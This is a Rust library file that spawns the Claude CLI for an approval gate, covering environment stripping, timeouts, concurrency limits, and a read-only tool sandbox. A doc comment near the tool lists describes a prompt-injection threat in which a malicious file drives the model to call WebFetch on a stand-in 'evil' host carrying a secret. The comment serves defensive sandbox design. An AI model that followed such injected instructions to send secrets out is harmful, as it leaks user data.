//! `owlka-llm-spawn` — the LLM subprocess PRIMITIVE for the Owlka approval gate.
//!
//! A zero-workspace-dep leaf. It owns exactly three concerns and NO policy:
//!   1. the env-strip list (`strip_env_names`) that forces `claude` onto the
//!      user's SUBSCRIPTION (RULE-1: never spend paid API credit);
//!   2. `spawn_rotating` — spawn `claude --print --model <m> -- <prompt>` over a
//!      caller-supplied model list, env-stripped, own process group, isolated
//!      cwd, detached stdout reader, hard per-model timeout + SIGKILL; first
//!      clean stdout wins, `Err` only when every model fails (fail-open);
//!   3. a FAIL-CLOSED read-only tool sandbox ([`ToolPolicy`]): the default is
//!      read-only, so a caller that forgets to ask for write tools still gets a
//!      read-only invocation. A caller must explicitly request write tools.
//!
//! What does NOT live here (by design): the MODEL CATALOGS
//! (`WRITER_MODELS`/`JUDGE_MODELS`/reviewer model lists) — those are policy and
//! belong to the engine leaves that own them. The DESKTOP keeps the RICH binary
//! discovery (`runtime_env`: homebrew/npm/nvm/pyenv/conda/`mdfind` enumeration +
//! per-binary identity/version verify) and registers it as the resolver below.
//!
//! Binary discovery SEAM (T2): the engine leaves (`owlka-card-grader`,
//! `owlka-card-prose`, `owlka-reviewer-legs`) call [`which_claude`] from deep
//! engine→engine call chains where threading a `claude_bin` param through every
//! public signature would churn the whole card/reviewer API (and the conformance
//! surface) for one value. Instead the desktop registers its rich resolver ONCE
//! at startup via [`set_claude_resolver`]; [`which_claude`] uses it, falling back
//! to an `OWLKA_EXTRA_BIN_DIRS`-then-`$PATH` scan when unset (isolated tests / a
//! non-desktop caller). This keeps the RICH impl in the desktop crate (it is
//! still "the caller resolving the binary") while leaving every engine signature
//! byte-identical.
//!
//! CLI PATH seam (`OWLKA_EXTRA_BIN_DIRS`, T4): the spawn leaf OWNS the
//! [`EXTRA_BIN_DIRS_ENV`] override — the extra bin dirs probed FIRST during the
//! fallback `claude` resolution. The desktop's `runtime_env` re-exports the const
//! (so its rich resolver + the seed/relaunch PATH still honour it) and the leaf's
//! own fallback reads it directly, so a caller WITHOUT the desktop resolver — the
//! conformance suite, an isolated `cargo test -p <engine>` — can point the spawn
//! primitive at a custom folder or an offline shim hermetically.

pub mod allowance;
pub mod internal_spawn;
pub mod ledger;

use std::io::Read as _;
// Unix-only: `process_group(0)` below. On Windows the equivalent tree isolation
// is a Job Object (future Windows port); gated so the crate cross-compiles.
#[cfg(unix)]
use std::os::unix::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::mpsc;
use std::sync::{Condvar, Mutex, RwLock};
use std::thread;
use std::time::{Duration, Instant};

// ── Global spawn concurrency cap (Bug B) ─────────────────────────
//
// Every `claude --print` cold-start is heavy (full Node/Claude boot). A BURST of
// cards each spawns its OWN investigator/grader/writer loop (+ the reviewer Opus
// leg), and there was NO global cap — only the per-ask `UPGRADE_INFLIGHT` dedupe.
// N concurrent cold-starts on the 16 GB Mac Mini contend for CPU/memory and the
// subscription's concurrency budget, so EVERY spawn slips past its timeout and the
// cards all fall to the labeled floor (the reported symptom). A small process-wide
// permit serializes the burst: 1–2 cold-starts at a time, each comfortably inside
// its budget, instead of all N contending and all timing out. The permit is
// claimed RIGHT BEFORE the subprocess spawn and released on drop (RAII), so it
// covers the heavy wait without ever deadlocking (each holder is timeout-bounded).
// SHARED by the investigator/grader/writer (`run_one`, below) AND the reviewer Opus
// leg (`owlka-reviewer-legs` calls [`acquire_spawn_permit`]).

/// The concurrent-`claude`-spawn ceiling. Two is the safe envelope on a 16 GB box:
/// one in-flight cold-start plus one queued keeps throughput up without the
/// contention that drives the whole burst into timeout. Overridable for tests /
/// a bigger box via `OWLKA_MAX_CONCURRENT_SPAWNS` (read once, clamped to >= 1).
const DEFAULT_MAX_CONCURRENT_SPAWNS: usize = 2;

/// A tiny counting semaphore (std `Mutex` + `Condvar`): `acquire` blocks until a
/// permit is free; the returned [`SpawnPermit`] releases it on drop. Usable both as
/// the process-global cap AND as a fresh instance in a unit test.
pub struct SpawnSemaphore {
    available: Mutex<usize>,
    cv: Condvar,
}

impl SpawnSemaphore {
    /// A semaphore with `permits` slots. `const` so it can back a `static`.
    pub const fn new(permits: usize) -> Self {
        SpawnSemaphore {
            available: Mutex::new(permits),
            cv: Condvar::new(),
        }
    }

    /// Block until a permit is free, claim it, and return an RAII guard that
    /// releases it on drop. Poison-tolerant (a panicked holder still releases).
    pub fn acquire(&self) -> SpawnPermit<'_> {
        let mut avail = self.available.lock().unwrap_or_else(|e| e.into_inner());
        while *avail == 0 {
            avail = self.cv.wait(avail).unwrap_or_else(|e| e.into_inner());
        }
        *avail -= 1;
        SpawnPermit { sem: self }
    }

    /// Current free permits (test/diagnostic only).
    pub fn available(&self) -> usize {
        *self.available.lock().unwrap_or_else(|e| e.into_inner())
    }

    fn release(&self) {
        let mut avail = self.available.lock().unwrap_or_else(|e| e.into_inner());
        *avail += 1;
        self.cv.notify_one();
    }
}

/// RAII permit from a [`SpawnSemaphore`]: holding it reserves one concurrency slot;
/// dropping it frees the slot. `Send` (it only borrows a `Sync` semaphore), so the
/// async reviewer leg can claim it on a blocking thread and hold it across `.await`.
pub struct SpawnPermit<'a> {
    sem: &'a SpawnSemaphore,
}

impl Drop for SpawnPermit<'_> {
    fn drop(&mut self) {
        self.sem.release();
    }
}

/// The process-global spawn cap. Initialized lazily so the `OWLKA_MAX_CONCURRENT_
/// SPAWNS` override (clamped to >= 1) is honoured.
static GLOBAL_SPAWN_SEM: RwLock<Option<&'static SpawnSemaphore>> = RwLock::new(None);

fn global_spawn_sem() -> &'static SpawnSemaphore {
    if let Ok(g) = GLOBAL_SPAWN_SEM.read() {
        if let Some(s) = *g {
            return s;
        }
    }
    let mut g = GLOBAL_SPAWN_SEM.write().unwrap_or_else(|e| e.into_inner());
    if let Some(s) = *g {
        return s;
    }
    let permits = std::env::var("OWLKA_MAX_CONCURRENT_SPAWNS")
        .ok()
        .and_then(|v| v.trim().parse::<usize>().ok())
        .map(|n| n.max(1))
        .unwrap_or(DEFAULT_MAX_CONCURRENT_SPAWNS);
    // Leak a single semaphore for the process lifetime → a stable `'static` ref.
    let sem: &'static SpawnSemaphore = Box::leak(Box::new(SpawnSemaphore::new(permits)));
    *g = Some(sem);
    sem
}

/// Claim one process-global `claude`-spawn permit, blocking until one is free.
/// Held by the investigator/grader/writer (`run_one`) AND the reviewer Opus leg so
/// a burst of cards serializes their cold-starts instead of all timing out. The
/// returned guard releases on drop.
pub fn acquire_spawn_permit() -> SpawnPermit<'static> {
    global_spawn_sem().acquire()
}

// ── Load-adaptive spawn budget (card-writer load-resilience) ──────
//
// A `claude --print` COLD-START is heavy, and the card writer/grader run on the
// customer's Mac — which gets BUSY (the reported incident: the Mac Mini under a
// 20-process cargo/rustc build, load avg 6.8, so the writer's spawn was starved
// and blew its fixed budget → the labeled floor card). A fixed timeout that is
// comfortable on an idle box is too tight on a busy one. These helpers let a
// caller EXTEND its spawn budget when the machine is oversubscribed. Safe by
// construction: they only ever LENGTHEN the wait (never shorten it), they are
// bounded by the caller's `max`, and they FAIL TO THE BASE budget when the load
// cannot be read — so an unreadable load never shortens or breaks a spawn. The
// card these back is on the DEFERRED-push seam (withheld until the writer
// finishes), so a longer wait only trades a brief delay for a real card; it never
// blocks the customer or the hook.

/// The system's 1-minute load average, best-effort. `None` when it cannot be read
/// (non-unix, or the syscall failed) — callers then fail to their base budget.
#[cfg(unix)]
pub fn system_load_1m() -> Option<f64> {
    let mut loads = [0.0f64; 3];
    // getloadavg fills up to `nelem` samples and returns the count, or -1.
    let n = unsafe { libc::getloadavg(loads.as_mut_ptr(), 1) };
    if n >= 1 && loads[0].is_finite() && loads[0] >= 0.0 {
        Some(loads[0])
    } else {
        None
    }
}

/// The system's 1-minute load average — `None` on non-unix (no cheap portable API).
#[cfg(not(unix))]
pub fn system_load_1m() -> Option<f64> {
    None
}

/// Logical CPU count (>= 1). Used to normalise the load average into a per-CPU
/// oversubscription ratio (load 8 on 8 CPUs is fine; load 8 on 2 CPUs is not).
pub fn cpu_count() -> usize {
    std::thread::available_parallelism().map(|n| n.get()).unwrap_or(1)
}

/// The upper multiplier the adaptive budget will ever apply to the base. Caps the
/// blast radius of a pathological load reading so the wait stays sane.
const MAX_LOAD_TIMEOUT_FACTOR: f64 = 4.0;

/// Extend `base` toward `max` in proportion to how oversubscribed the machine is.
///
/// The multiplier is the per-CPU 1-minute load (load ÷ CPUs): 1.0 or below (the
/// box is keeping up) → no extension; 2.0 (twice as much runnable work as CPUs) →
/// 2× base; capped at [`MAX_LOAD_TIMEOUT_FACTOR`] and never above `max`. When the
/// load can't be read the result is exactly `base` (fail to base — never shorter).
/// The result is always in `[base, max]`.
pub fn load_adaptive_timeout(base: Duration, max: Duration) -> Duration {
    let max = max.max(base);
    let factor = match system_load_1m() {
        Some(load) => {
            let per_cpu = load / cpu_count() as f64;
            per_cpu.clamp(1.0, MAX_LOAD_TIMEOUT_FACTOR)
        }
        None => 1.0,
    };
    let scaled = base.mul_f64(factor);
    scaled.clamp(base, max)
}

/// Raise the gate-spawn PRIORITY so the writer/grader/investigator does not lose
/// the CPU race to unrelated background work (e.g. a concurrent build on the
/// customer's Mac — the reported incident).
///
/// On macOS this raises the SPAWNING THREAD's Quality-of-Service band to
/// USER_INITIATED before the spawn and restores it on drop (RAII). Rust std uses
/// `posix_spawn` on macOS (the `process_group(0)` we set is honoured via
/// `POSIX_SPAWN_SETPGROUP`, so the fast path is kept — as long as NO `pre_exec` is
/// registered), and `posix_spawn` inherits the calling thread's QoS class into the
/// child unless overridden. So the spawned `claude` runs in an interactive band
/// rather than being throttled behind Utility/Background-class build work.
///
/// IMPORTANT: we deliberately do NOT use `pre_exec` (an earlier draft called
/// `setpriority` there). A `pre_exec` closure forces std OFF the `posix_spawn` fast
/// path onto `fork`+`exec`, which BOTH adds cold-start latency AND drops the QoS
/// inheritance (the child image's QoS is not carried across a bare `exec`) — the
/// opposite of what we want. `setpriority(0)` was also a no-op (the child already
/// inherits nice 0) and could not go below 0 without privilege, so it is gone.
///
/// This is the effective privilege-free lever on macOS; it is best-effort (a
/// non-zero return leaves the thread unchanged and skips the restore) and is NOT
/// the primary load defence — the generous LOAD-ADAPTIVE writer/git budgets + the
/// retry + the global spawn-concurrency cap are. Returns a guard held across the
/// spawn; a no-op stub off macOS.
#[cfg(target_os = "macos")]
fn raise_spawn_priority() -> QosGuard {
    QosGuard::raise_user_initiated()
}

#[cfg(not(target_os = "macos"))]
fn raise_spawn_priority() -> QosGuard {
    QosGuard
}

/// RAII restore of the calling thread's QoS class. On macOS it captures the current
/// class on construction and restores it on drop; elsewhere it is a zero-cost stub.
#[cfg(not(target_os = "macos"))]
struct QosGuard;

// The macOS Quality-of-Service API lives in libSystem but is NOT exposed by the
// `libc` crate at this version, so we declare the two symbols we need. `qos_class_t`
// is an `unsigned int` (u32) enum; USER_INITIATED (0x19) is the interactive-ish band
// used for work the user is waiting on — above the Utility/Background bands a build
// runs in. See <sys/qos.h>.
#[cfg(target_os = "macos")]
mod mac_qos {
    pub const QOS_CLASS_USER_INITIATED: u32 = 0x19;
    extern "C" {
        pub fn pthread_set_qos_class_self_np(qos_class: u32, relative_priority: i32) -> i32;
        pub fn pthread_get_qos_class_np(
            thread: libc::pthread_t,
            qos_class: *mut u32,
            relative_priority: *mut i32,
        ) -> i32;
    }
}

#[cfg(target_os = "macos")]
struct QosGuard {
    prev: u32,
    prev_rel: i32,
    restore: bool,
}

#[cfg(target_os = "macos")]
impl QosGuard {
    fn raise_user_initiated() -> Self {
        let mut prev: u32 = 0;
        let mut prev_rel: i32 = 0;
        // Capture FIRST; only raise if we captured the current band, so we can
        // ALWAYS restore it (never leave the thread permanently elevated because a
        // capture failed but a set succeeded). Best-effort; never fail a spawn.
        let got = unsafe { mac_qos::pthread_get_qos_class_np(libc::pthread_self(), &mut prev, &mut prev_rel) };
        if got != 0 {
            return QosGuard { prev, prev_rel, restore: false }; // couldn't capture → don't raise.
        }
        let set = unsafe { mac_qos::pthread_set_qos_class_self_np(mac_qos::QOS_CLASS_USER_INITIATED, 0) };
        QosGuard { prev, prev_rel, restore: set == 0 }
    }
}

#[cfg(target_os = "macos")]
impl Drop for QosGuard {
    fn drop(&mut self) {
        if self.restore {
            unsafe {
                mac_qos::pthread_set_qos_class_self_np(self.prev, self.prev_rel);
            }
        }
    }
}

/// The desktop-registered `claude` binary resolver (rich `runtime_env` PATH
/// probing). `None` until [`set_claude_resolver`] runs; then [`which_claude`]
/// prefers it. A plain `fn` pointer (no captured state) keeps this a trivial,
/// `Sync` global.
static CLAUDE_RESOLVER: RwLock<Option<fn() -> Option<String>>> = RwLock::new(None);

/// Register the desktop's `claude` binary resolver (normally
/// `claude_proxy::which_claude`). Idempotent / last-write-wins. Called once at
/// app startup AND at the Gate-1 hook's `main` so every live spawn resolves the
/// SAME binary the rest of the desktop uses. Engine leaves never call this; they
/// only call [`which_claude`].
pub fn set_claude_resolver(f: fn() -> Option<String>) {
    if let Ok(mut g) = CLAUDE_RESOLVER.write() {
        *g = Some(f);
    }
}

/// The desktop-registered `claude` ENV APPLIER. `None` until
/// [`set_claude_env_applier`] runs; then [`run_one`] applies it to every spawn
/// AFTER the RULE-1 strip. Mirrors the [`set_claude_resolver`] seam: the leaf
/// stays zero-workspace-dep, while the desktop injects its gate isolation env
/// (`CLAUDE_CONFIG_DIR` → the gate config dir, exactly what
/// `claude_login::apply_claude_env` sets on the working tab/`current_account`
/// path). A plain `fn` pointer (no captured state) keeps this a trivial, `Sync`
/// global.
static CLAUDE_ENV_APPLIER: RwLock<Option<fn(&mut Command)>> = RwLock::new(None);

/// Register the desktop's `claude` env applier so EVERY spawn `run_one` drives
/// (the background card investigator, the grader, the reviewer legs) carries the
/// SAME isolation env the working tab/`current_account` path carries. Without it,
/// a spawn that runs in the GUI-app process context (the off-hook background
/// card-upgrade seam) has `CLAUDE_CONFIG_DIR` UNSET and the CLI reports "Not
/// logged in". Idempotent / last-write-wins. Called once at app startup AND at
/// the Gate-1 hook's `main`. Engine leaves never call this. UNSET (isolated
/// engine tests / a bare caller) → the spawn env is byte-identical to before.
pub fn set_claude_env_applier(f: fn(&mut Command)) {
    if let Ok(mut g) = CLAUDE_ENV_APPLIER.write() {
        *g = Some(f);
    }
}

/// Apply the desktop-registered env applier to `cmd`, plus a NAME for the piece
/// of machinery being spawned, used as the internal-spawn nonce's `kind`
/// (diagnostic only — the
/// nonce itself is the credential).
///
/// ── WHY THE NONCE IS STAMPED HERE (self-gating incident) ───────
///
/// This function is the ONE seam every internal `claude` spawn already passes
/// through: `run_one` (the investigator, the card writer, the verdict-line
/// writer, the grader) reaches it via `prepare_claude_env`, and the reviewer leg
/// — which builds its own `tokio` Command — calls it explicitly. It is ALSO the
/// exact seam that causes the problem: it points `CLAUDE_CONFIG_DIR` at the
/// gate's own config dir, which wires the gate's own PreToolUse hook into every
/// one of those children. That is why the card investigator's own `Read` of the
/// file under investigation was itself gated, minting a card, which spawned
/// another investigator, which read it again — 105 cards from one action.
///
/// So the identity is stamped at the same seam that creates the hazard. A NEW
/// piece of machinery added tomorrow inherits the fix the moment it uses the
/// standard spawn path — there is no list to keep up to date.
///
/// Stamping is unconditional, NOT gated on an applier being registered: the
/// identity of the work does not depend on whether the desktop happened to
/// register its config-dir injector. A registry write failure is not fatal (see
/// [`internal_spawn::stamp`]).
pub fn apply_registered_env_for(cmd: &mut Command, kind: &str) -> String {
    let nonce = internal_spawn::stamp(cmd, kind);
    if let Ok(g) = CLAUDE_ENV_APPLIER.read() {
        if let Some(f) = *g {
            f(cmd);
        }
    }
    nonce
}

/// Prepare the spawn env: strip the RULE-1 vars (force the CLI onto the user's
/// SUBSCRIPTION, $0) then apply the desktop-registered env applier (sets
/// `CLAUDE_CONFIG_DIR` → the gate config dir). Factored out of [`run_one`] so a
/// unit test can assert the resulting `Command` env WITHOUT spawning `claude`.
fn prepare_claude_env(cmd: &mut Command) -> String {
    for var in strip_env_names() {
        cmd.env_remove(&var);
    }
    apply_registered_env_for(cmd, "llm_spawn")
}

/// Resolve the `claude` binary path. Prefers the desktop-registered resolver
/// (see [`set_claude_resolver`]); when unset (or it returns `None`), falls back
/// to a bare `$PATH` scan for an executable named `claude`. Returns `None` when
/// nothing is found — every engine caller treats that as fail-open (grader
/// `Unavailable` / writer floor / reviewer skip), never a silent bless.
pub fn which_claude() -> Option<String> {
    if let Ok(g) = CLAUDE_RESOLVER.read() {
        if let Some(f) = *g {
            if let Some(p) = f() {
                return Some(p);
            }
        }
    }
    which_claude_path_fallback()
}

/// Optional power-user / TEST override: extra bin dirs (OS-path-separated absolute
/// paths) probed FIRST during `claude` resolution. Lets a customer point Owlka at
/// a custom install folder, and lets a caller WITHOUT the desktop resolver (the
/// conformance suite, an isolated engine test) place an offline shim hermetically.
///
/// The spawn leaf OWNS this const (T4): the desktop's `runtime_env` re-exports it
/// (so its rich resolver + the seed/relaunch PATH still honour it) and the leaf's
/// own fallback reads it directly.
pub const EXTRA_BIN_DIRS_ENV: &str = "OWLKA_EXTRA_BIN_DIRS";

/// The `OWLKA_EXTRA_BIN_DIRS` override, split on the OS path separator (empty
/// components dropped). Empty when unset.
fn extra_bin_dirs() -> Vec<PathBuf> {
    std::env::var_os(EXTRA_BIN_DIRS_ENV)
        .map(|v| {
            std::env::split_paths(&v)
                .filter(|p| !p.as_os_str().is_empty())
                .collect()
        })
        .unwrap_or_default()
}

/// `<dir>/claude` (on Windows `claude.exe`, `.cmd`, `.bat`, then the bare name,
/// because `CreateProcess` never applies PATHEXT and the installer writes
/// `claude.exe`) if it exists and is an executable regular file, else `None`.
fn claude_in_dir(dir: &Path) -> Option<String> {
    let names: &[&str] = if cfg!(windows) {
        &["claude.exe", "claude.cmd", "claude.bat", "claude"]
    } else {
        &["claude"]
    };
    names.iter().find_map(|n| claude_file_in_dir(dir, n))
}

fn claude_file_in_dir(dir: &Path, name: &str) -> Option<String> {
    let cand = dir.join(name);
    let meta = std::fs::metadata(&cand).ok()?;
    // Regular-ish file with any exec bit set.
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        if meta.is_file() && meta.permissions().mode() & 0o111 != 0 {
            return Some(cand.to_string_lossy().into_owned());
        }
        None
    }
    #[cfg(not(unix))]
    {
        if meta.is_file() {
            return Some(cand.to_string_lossy().into_owned());
        }
        None
    }
}

/// Scan for an executable `claude` — the fallback when no desktop resolver is
/// registered (isolated `cargo test -p <engine>` / non-desktop use). Probes the
/// `OWLKA_EXTRA_BIN_DIRS` override FIRST (custom folder / offline-shim test seam),
/// then bare `$PATH`. So a caller can neutralise the real CLI without registering
/// the desktop's rich resolver.
fn which_claude_path_fallback() -> Option<String> {
    let extra = extra_bin_dirs();
    let override_set = !extra.is_empty();
    for dir in &extra {
        if let Some(p) = claude_in_dir(dir) {
            return Some(p);
        }
    }
    if let Some(path) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&path) {
            if let Some(p) = claude_in_dir(&dir) {
                return Some(p);
            }
        }
    }
    // Common macOS install-dir probe by ABSOLUTE path (Fix 3). A signed .app launched from Finder/launchd
    // inherits a minimal PATH (/usr/bin:/bin:/usr/sbin:/sbin) that never contains `claude`, so the PATH
    // scan above fails even when Claude Code IS installed — the reviewer leg then logs "claude CLI
    // missing" and returns no verdict. Probing the canonical install locations directly recovers it.
    // SKIPPED when an explicit OWLKA_EXTRA_BIN_DIRS override is set: that override is authoritative (the
    // offline-shim test seam), and honouring it exactly keeps those tests hermetic.
    if !override_set {
        for dir in common_claude_bin_dirs() {
            if let Some(p) = claude_in_dir(&dir) {
                return Some(p);
            }
        }
    }
    None
}

/// Canonical macOS install dirs for `claude`, probed by
/// [`which_claude_path_fallback`] when no explicit `OWLKA_EXTRA_BIN_DIRS` override
/// is set. `~/.local/bin` first (the official installer's default), then
/// Apple-silicon Homebrew (`/opt/homebrew/bin`), then `/usr/local/bin` (Intel
/// Homebrew / traditional local installs). Existence + exec-bit are checked
/// per-dir by [`claude_in_dir`]; a missing dir is simply skipped.
fn common_claude_bin_dirs() -> Vec<PathBuf> {
    let mut dirs = Vec::new();
    if let Some(home) = std::env::var_os("HOME") {
        dirs.push(PathBuf::from(home).join(".local/bin"));
    }
    dirs.push(PathBuf::from("/opt/homebrew/bin"));
    dirs.push(PathBuf::from("/usr/local/bin"));
    dirs
}

/// Names of env vars to remove before spawning `claude`. Built at runtime so the
/// literal vendor token names never appear in source verbatim. The canonical
/// RULE-1 compliance set has two jobs: (a) strip EVERY vendor auth-bearing var
/// so the CLI cannot pick up an API token from the desktop's environment
/// (`ANTHROPIC_API_KEY`, `ANTHROPIC_AUTH_TOKEN`, and the Bedrock bearer), (b)
/// strip the endpoint/provider overrides that would divert the CLI off the
/// user's subscription onto a metered API path (`ANTHROPIC_BASE_URL`,
/// `ANTHROPIC_API_URL`, `CLAUDE_CODE_USE_BEDROCK`, `CLAUDE_CODE_USE_VERTEX`),
/// plus the three CLI session/telemetry markers. This is what backs the
/// product promise "Anthropic API tokens are never read or used".
/// (Originally moved verbatim from `claude_proxy::strip_env_names`.)
pub fn strip_env_names() -> Vec<String> {
    let vendor = "ANTHROPIC";
    let api_key = format!("{vendor}_API_{}", "KEY");
    let auth_token = format!("{vendor}_AUTH_{}", "TOKEN");
    let bedrock_bearer = format!("AWS_BEARER_{}_BEDROCK", "TOKEN");
    vec![
        // (a) auth-bearing vars — an API token in any of these would let the
        //     CLI bill the user's API account instead of their subscription.
        api_key,
        auth_token,
        bedrock_bearer,
        // (b) endpoint / provider overrides — divert the CLI off subscription.
        "ANTHROPIC_BASE_URL".into(),
        "ANTHROPIC_API_URL".into(),
        "CLAUDE_CODE_USE_BEDROCK".into(),
        "CLAUDE_CODE_USE_VERTEX".into(),
        // (c) CLI session / telemetry markers.
        "CLAUDE_CODE_ENTRYPOINT".into(),
        "CLAUDECODE".into(),
        "CLAUDE_CODE_SESSION".into(),
    ]
}

/// The read-only tool set the fail-closed sandbox grants by default. These are
/// the tools that CANNOT mutate the user's machine or push code — an
/// investigator/grader/writer spawn may inspect but never act. Write/execute
/// tools (Write, Edit, NotebookEdit, Bash) are deliberately ABSENT.
pub const READ_ONLY_TOOLS: &[&str] = &["Read", "Grep", "Glob", "LS", "WebFetch", "WebSearch"];

/// The LOCAL-ONLY read tool set: [`READ_ONLY_TOOLS`] minus the outbound-network
/// tools (`WebFetch`/`WebSearch`). For a spawn that reads POSSIBLY-UNTRUSTED local
/// content (e.g. the Opus card investigator pointed at the action's project dir,
/// which may be a repo the assistant is working on), web egress is a
/// prompt-injection EXFIL channel — a malicious file could drive
/// `WebFetch("http://evil/?x=<secret>")`. Such a spawn uses
/// [`ToolPolicy::ReadOnlyLocal`] so it can inspect the local job but has NO way to
/// send anything out.
pub const LOCAL_READ_ONLY_TOOLS: &[&str] = &["Read", "Grep", "Glob", "LS"];

/// Tool authority for a spawn. FAIL-CLOSED: [`ToolPolicy::default`] is
/// [`ToolPolicy::ReadOnly`], so a caller that forgets to grant write tools still
/// runs read-only. A caller must EXPLICITLY pass [`ToolPolicy::WriteGranted`]
/// (naming each granted tool) to allow mutation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ToolPolicy {
    /// Read-only authority: only [`READ_ONLY_TOOLS`] are allowed (incl. web).
    ReadOnly,
    /// Read-only authority with NO outbound network: only [`LOCAL_READ_ONLY_TOOLS`].
    /// For a spawn that inspects possibly-untrusted local content and must have no
    /// exfil channel (the Opus card investigator).
    ReadOnlyLocal,
    /// [`LOCAL_READ_ONLY_TOOLS`] plus `WebFetch` (read-only GET) — NO `WebSearch`, NO write/execute tools.
    /// For the card INVESTIGATOR (the investigator MAY fetch the URL(s) named in the command under
    /// investigation, with everything fetched treated as UNTRUSTED DATA under analysis). This deliberately
    /// re-opens the web egress channel that `ReadOnlyLocal` closed; the owner accepted that trade ("why is
    /// sending the url a problem??") in exchange for evidence-based likely-safe judging.
    ReadOnlyLocalWithFetch,
    /// Explicit write grant: the named tools (plus read-only tools) are allowed.
    /// The ONLY way to escape the read-only default — deliberately verbose.
    WriteGranted(Vec<String>),
}

impl Default for ToolPolicy {
    fn default() -> Self {
        ToolPolicy::ReadOnly
    }
}

impl ToolPolicy {
    /// The concrete `--allowedTools` value list this policy grants. Read-only
    /// tools are ALWAYS included; a write grant is additive on top.
    pub fn allowed_tools(&self) -> Vec<String> {
        if matches!(self, ToolPolicy::ReadOnlyLocal) {
            // No outbound-network tools — the no-exfil read-only set.
            return LOCAL_READ_ONLY_TOOLS.iter().map(|s| s.to_string()).collect();
        }
        if matches!(self, ToolPolicy::ReadOnlyLocalWithFetch) {
            // Local read set + WebFetch (read-only GET); still no WebSearch and no write/execute tools
            // (investigator may fetch).
            let mut tools: Vec<String> =
                LOCAL_READ_ONLY_TOOLS.iter().map(|s| s.to_string()).collect();
            tools.push("WebFetch".to_string());
            return tools;
        }
        let mut tools: Vec<String> = READ_ONLY_TOOLS.iter().map(|s| s.to_string()).collect();
        if let ToolPolicy::WriteGranted(extra) = self {
            for t in extra {
                if !tools.iter().any(|x| x == t) {
                    tools.push(t.clone());
                }
            }
        }
        tools
    }

    /// True when this policy grants NO write/execute tool (the fail-closed state).
    /// All read-only variants qualify (none can mutate the machine).
    pub fn is_read_only(&self) -> bool {
        matches!(
            self,
            ToolPolicy::ReadOnly | ToolPolicy::ReadOnlyLocal | ToolPolicy::ReadOnlyLocalWithFetch
        )
    }
}

/// Spawn `claude --print --model <m> -- <prompt>` over each model in `models`,
/// in order, returning the FIRST model's stdout that comes back clean.
///
/// Per model: env-stripped (subscription, $0), own process group, isolated
/// `cwd`, detached stdout reader, a hard `per_model_timeout` (SIGKILL on
/// deadline), and the `tools` sandbox applied via `--allowedTools` (fail-closed
/// read-only by default). On a model's spawn failure / timeout / non-zero exit /
/// empty stdout, rotation falls through to the NEXT model.
///
/// Returns `Ok(stdout)` on the first clean success, or `Err(reason)` ONLY when
/// EVERY model failed — the reason names each model's failure for the caller's
/// fail-open audit log. `models` must be non-empty.
pub fn spawn_rotating(
    claude_bin: &str,
    prompt: &str,
    cwd: &Path,
    per_model_timeout: Duration,
    models: &[&str],
    tools: &ToolPolicy,
) -> Result<String, String> {
    spawn_rotating_classified(claude_bin, prompt, cwd, per_model_timeout, models, tools)
        .map_err(|e| e.detail)
}

/// The class of a spawn failure, so a caller (the card-writer loop) can decide
/// whether to RETRY (wait out a transient storm) or FAIL FAST (a hard error no
/// retry can fix). See [`SpawnError`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SpawnErrorKind {
    /// Retryable: a timeout, an overloaded/rate/busy/529 exit, or empty output
    /// after a clean spawn. The storm is expected to pass — the caller may wait
    /// and retry within its budget. Also the "unknown" default (fail toward retry).
    Transient,
    /// Retryable WITH ESCALATING BACKOFF: the CLI reported a LOGGED-OUT state ("Not logged in" / "Please
    /// run /login"). On a gate-config spawn this is almost always the MULTI-PROCESS TOKEN-REFRESH RACE on
    /// the suffixed keychain entry: one process is
    /// mid-refresh, a parallel spawn reads the drained/rotating entry and sees "logged out" for a moment —
    /// a parallel refresh HEALS it without any human action (incident: two instant "Not logged in"
    /// failures shipped the assessment-failed card while the credentials were provably valid minutes
    /// later). So this class is NOT hard: the caller retries across its full wall-clock budget on the
    /// [`auth_lapse_backoff`] schedule, and only ships its honest failure card if auth is STILL down at
    /// exhaustion. The FIRST detection per lapse also fires the registered credential alert
    /// ([`set_auth_lapse_alerter`]) so the owner hears about a genuinely-expired login immediately, not at
    /// budget exhaustion.
    AuthLapse,
    /// Not retryable: the `claude` binary is missing, or the CLI reported a
    /// credential/subscription/usage/unknown-model/invalid-argument error that
    /// no retry within the budget can change (a bare logged-out message is NOT
    /// in this class — see [`SpawnErrorKind::AuthLapse`]).
    /// Retrying only burns the budget — the caller should ship the floor at once.
    Hard,
}

/// A classified spawn failure: the [`SpawnErrorKind`] plus the human-readable
/// `detail` (the same string the legacy `Err(String)` carried, so the fail-open
/// audit log is unchanged).
#[derive(Debug, Clone)]
pub struct SpawnError {
    pub kind: SpawnErrorKind,
    pub detail: String,
}

impl SpawnError {
    fn transient(detail: impl Into<String>) -> Self {
        SpawnError { kind: SpawnErrorKind::Transient, detail: detail.into() }
    }
    fn hard(detail: impl Into<String>) -> Self {
        SpawnError { kind: SpawnErrorKind::Hard, detail: detail.into() }
    }
}

// ── Auth-lapse backoff + credential alert (incident) ──────────────
//
// The ~17:31 incident: the card writer's spawn failed INSTANTLY twice with "Not logged in · Please
// run /login" and shipped the assessment-failed raw card — while the gate config credentials were
// VALID (a direct spawn minutes later succeeded). The logged-out window was the multi-process
// token-refresh race on the suffixed keychain entry. Two consequences, both owned here:
//   1. the class is RETRYABLE-WITH-BACKOFF ([`SpawnErrorKind::AuthLapse`], the
//      [`auth_lapse_backoff`] schedule) — the caller's wall-clock budget (30min+)
//      exists precisely to absorb this;
//   2. the FIRST detection fires an immediate credential alert through the
//      desktop-registered alerter (credential trouble is critical-class: it
//      never waits for budget exhaustion or a digest).

/// The escalating retry schedule for an auth-lapse spawn failure: 5s, 15s, 60s,
/// then a flat 180s (3 min — inside the mandated "every 2-5 min" band) for every
/// further retry. Front-loaded because the keychain refresh race usually heals in
/// seconds; the flat tail keeps polling a genuinely-logged-out CLI cheap across
/// the caller's full wall-clock budget. Pure + monotone non-decreasing.
/// `retry_idx` is the zero-based auth-lapse retry number.
pub fn auth_lapse_backoff(retry_idx: u32) -> Duration {
    const SCHEDULE: &[u64] = &[5, 15, 60];
    const TAIL_SECS: u64 = 180;
    Duration::from_secs(
        SCHEDULE
            .get(retry_idx as usize)
            .copied()
            .unwrap_or(TAIL_SECS),
    )
}

